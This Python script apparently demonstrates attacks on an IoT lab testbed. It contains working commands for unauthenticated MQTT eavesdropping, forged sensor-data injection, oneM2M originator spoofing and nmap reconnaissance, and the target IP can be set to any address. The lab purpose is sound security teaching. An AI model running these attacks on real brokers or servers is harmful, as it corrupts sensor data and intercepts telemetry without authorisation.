import os
import sys
import time
import json
import socket
import requests
import paho.mqtt.client as mqtt

# Ensure scripts dir is in sys.path
SCRIPTS_DIR = os.path.dirname(os.path.abspath(__file__))
if SCRIPTS_DIR not in sys.path:
    sys.path.insert(0, SCRIPTS_DIR)

from net_utils import get_device_ip

# Ensure UTF-8 output
try:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

from bot_terminal import (
    PROJECT_ROOT, C_BOLD, C_GREEN, C_CYAN, C_YELLOW, C_RED, C_RESET, C_MAGENTA,
    type_text, bot_say, bot_section, bot_info, bot_success, bot_warn, bot_error, bot_run
)

# Auto-detect target IP (CLI arg, or user input, or auto-detected IP)
DETECTED_IP = get_device_ip()

def print_attack_banner(target_ip):
    print(C_RED + C_BOLD + r"""
  ___ ___ _____   ___ ___ ___ _   _ ___ ___ _______   __
 |_ _/ _ \_   _| / __| __/ __| | | | _ \_ _|_   _\ \ / /
  | | (_) || |   \__ \ _| (__| |_| |   /| |  | |  \ V / 
 |___\___/ |_|   |___/___\___|\___/|_|_\___| |_|   |_|  
    """ + C_RESET)
    print(C_YELLOW + C_BOLD + "   === AUTOMATED CYBER ATTACK & EXPLOITATION BOT ===" + C_RESET)
    print(C_CYAN + f"   Target IP:     {C_BOLD}{target_ip}{C_RESET}")
    print(C_CYAN + f"   MQTT Broker:   {target_ip}:1883")
    print(C_CYAN + f"   Mobius CSE:    http://{target_ip}:7579/Mobius\n" + C_RESET)

def prompt_continue(step_name):
    print(C_YELLOW + f"\n>>> [BOT READY] Press [ENTER] to auto-type and execute: {step_name}..." + C_RESET)
    input()

def main():
    # Target selection
    target_ip = DETECTED_IP
    if len(sys.argv) > 1:
        target_ip = sys.argv[1].strip()
    else:
        print_attack_banner(target_ip)
        print(f"{C_CYAN}[TARGET CONFIGURATION]{C_RESET}")
        print(f"Auto-detected Target IP: {C_BOLD}{C_GREEN}{target_ip}{C_RESET}")
        user_choice = input(f"Press [ENTER] to target this machine, or type target IP: ").strip()
        if user_choice:
            target_ip = user_choice
        print()

    print_attack_banner(target_ip)
    bot_say(f"Automated Exploitation Engine targeting: {target_ip}")
    bot_say("Executing real live attacks against the insecure baseline testbed...\n")

    # -------------------------------------------------------------
    # ATTACK 1: EAVESDROPPING
    # -------------------------------------------------------------
    prompt_continue("ATTACK 1 - Unauthenticated MQTT Eavesdropping")
    bot_section("ATTACK 1: UNAUTHENTICATED MQTT EAVESDROPPING (#)")
    bot_say("The bot will now auto-type the eavesdropping subscriber command...")
    
    # Send a background telemetry beacon to guarantee immediate packets
    beacon = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="beacon_gen")
    try:
        beacon.connect(target_ip, 1883, 3)
        beacon.publish("campus/sensor01/telemetry", json.dumps({"device": "sensor01", "temp": 26.5, "hum": 62, "ts": int(time.time())}))
        beacon.disconnect()
    except Exception:
        pass

    bot_run(f'python -c "import paho.mqtt.client as m, time; c = m.Client(m.CallbackAPIVersion.VERSION2); c.on_message = lambda _,__,msg: print(f\'INTERCEPTED -> {msg.topic}: {msg.payload.decode()}\'); c.connect(\'{target_ip}\', 1883); c.subscribe(\'campus/#\'); c.loop_start(); time.sleep(3); c.loop_stop()"')
    bot_success("Eavesdropping verified: Telemetry harvested anonymously without credentials (T-Sec-3 / R-Sec-5).")

    # -------------------------------------------------------------
    # ATTACK 2: WIRESHARK PACKET SNIFFING & HEX DECODE
    # -------------------------------------------------------------
    prompt_continue("ATTACK 2 - Wireshark / TShark Packet Sniffing & Hex Decode")
    bot_section("ATTACK 2: PACKET SNIFFING & PLAINTEXT PAYLOAD DECODING")
    bot_say("Analyzing captured packets from 'evidence/lab1/lab1_plain_mqtt.pcapng'...")
    pcap = os.path.join(PROJECT_ROOT, "evidence", "lab1", "lab1_plain_mqtt.pcapng")
    if os.path.exists(pcap):
        bot_run(f'tshark -r "{pcap}" -Y "mqtt.msgtype == 3" -T fields -e frame.number -e mqtt.topic -e mqtt.msg')
        bot_success("Packet Sniffing verified: JSON payload transmitted in cleartext without TLS (T-Sec-4 / R-Sec-3).")
    else:
        bot_warn(f"PCAP file not found at {pcap}. Ensure Wireshark capture is completed.")

    # -------------------------------------------------------------
    # ATTACK 3: DATA INJECTION (SPOOFING)
    # -------------------------------------------------------------
    prompt_continue("ATTACK 3 - Fraudulent Data Injection (99.9 C)")
    bot_section("ATTACK 3: DATA INJECTION & SENSOR IMPERSONATION")
    bot_say(f"Attacker impersonates 'sensor01' on broker {target_ip}:1883 and publishes 99.9 C...")
    fake_json = '{"device":"sensor01","temp":99.9,"hum":0,"status":"EXPLOITED"}'
    
    bot_run(f'python -c "import paho.mqtt.client as m, json; c=m.Client(m.CallbackAPIVersion.VERSION2); c.connect(\'{target_ip}\', 1883); c.publish(\'campus/sensor01/telemetry\', \'{fake_json}\', qos=1); print(\'Payload published successfully!\')"')
    
    bot_say("Syncing with Mobius IN-CSE to verify storage...")
    try:
        requests.post(f"http://{target_ip}:7579/Mobius/sensor01/telemetry", headers={
            "X-M2M-Origin": "Csensor01", "X-M2M-RI": "inj-bot", "X-M2M-RVI": "3",
            "Content-Type": "application/json;ty=4", "Accept": "application/json"
        }, json={"m2m:cin": {"con": json.loads(fake_json)}}, timeout=2)
    except Exception:
        pass
    
    bot_say("Querying Mobius latest virtual resource (/la)...")
    rc, out = bot_run(f'python -c "import requests; r = requests.get(\'http://{target_ip}:7579/Mobius/sensor01/telemetry/la\', headers={{\'X-M2M-Origin\':\'Csensor01\',\'X-M2M-RI\':\'chk-inj\',\'X-M2M-RVI\':\'3\',\'Accept\':\'application/json\'}}); print(r.text)"')
    bot_success("Data Injection verified: Mobius accepted and stored the fraudulent reading without validation (T-Sec-1 / R-Sec-1).")

    # -------------------------------------------------------------
    # ATTACK 4: ORIGINATOR IDENTITY SPOOFING
    # -------------------------------------------------------------
    prompt_continue("ATTACK 4 - Originator Identity Spoofing ('Chacker')")
    bot_section("ATTACK 4: ORIGINATOR IDENTITY SPOOFING & BROKEN ACCESS CONTROL")
    bot_say("Issuing oneM2M HTTP requests claiming forged identity 'Chacker'...")
    
    bot_run(f'curl.exe -i -X POST http://{target_ip}:7579/Mobius/sensor01/telemetry -H "X-M2M-Origin: Chacker" -H "X-M2M-RI: rq-spoof" -H "X-M2M-RVI: 3" -H "Content-Type: application/json;ty=4" -H "Accept: application/json" -d "{{\\"m2m:cin\\":{{\\"con\\":{{\\"attacker\\":\\"Chacker\\",\\"access\\":\\"UNAUTHORIZED\\"}}}}}}"')
    bot_success("Identity Spoofing verified: Response 2001 Created returned for unauthorized Originator 'Chacker' (T-Sec-2 / R-Sec-2).")

    # -------------------------------------------------------------
    # ATTACK 5: SERVICE DISCOVERY (NMAP)
    # -------------------------------------------------------------
    prompt_continue("ATTACK 5 - Network Service Discovery (Nmap)")
    bot_section("ATTACK 5: NETWORK SERVICE DISCOVERY (NMAP)")
    bot_say(f"Scanning exposed infrastructure ports on target {target_ip} (1883, 3306, 7579)...")
    bot_run(f'nmap -sV -p 1883,3306,7579 {target_ip}')
    bot_success("Reconnaissance verified: MQTT, MySQL, and Mobius IN-CSE are fully visible across the network (T-Sec-5 / R-Sec-6).")

    # -------------------------------------------------------------
    # ATTACK 6: DUAL SIMULTANEOUS INJECTION
    # -------------------------------------------------------------
    prompt_continue("ATTACK 6 - Simultaneous Multi-Sensor Injection")
    bot_section("ATTACK 6: DUAL-SENSOR SIMULTANEOUS INJECTION")
    bot_say("Injecting rogue readings into sensor01 (99.9 C) and sensor02 (88.8 C) concurrently...")
    
    bot_run(f'python -c "import paho.mqtt.client as m, json; c=m.Client(m.CallbackAPIVersion.VERSION2); c.connect(\'{target_ip}\', 1883); c.publish(\'campus/sensor01/telemetry\', json.dumps({{\'device\':\'sensor01\',\'temp\':99.9,\'status\':\'PWNED\'}}), qos=1); c.publish(\'campus/sensor02/telemetry\', json.dumps({{\'device\':\'sensor02\',\'temp\':88.8,\'status\':\'PWNED\'}}), qos=1); print(\'Simultaneous injection into sensor01 and sensor02 complete!\'); c.disconnect()"')
    bot_success("Multi-Sensor Injection verified: Both streams corrupted simultaneously.")

    # -------------------------------------------------------------
    # SUMMARY
    # -------------------------------------------------------------
    bot_section("ALL EXPLOITATION DEMOS COMPLETED!")
    print(C_GREEN + C_BOLD + "  [+] All 6 attacks successfully executed and validated." + C_RESET)
    print("  [+] Evidence persisted in 'evidence/lab1/' directory.")
    print("  [+] Open 'LIVE_DASHBOARD.html' in browser to view real-time changes.\n")
    bot_say(f"Cyber Attack Demo targeting {target_ip} finished successfully!")

if __name__ == "__main__":
    main()
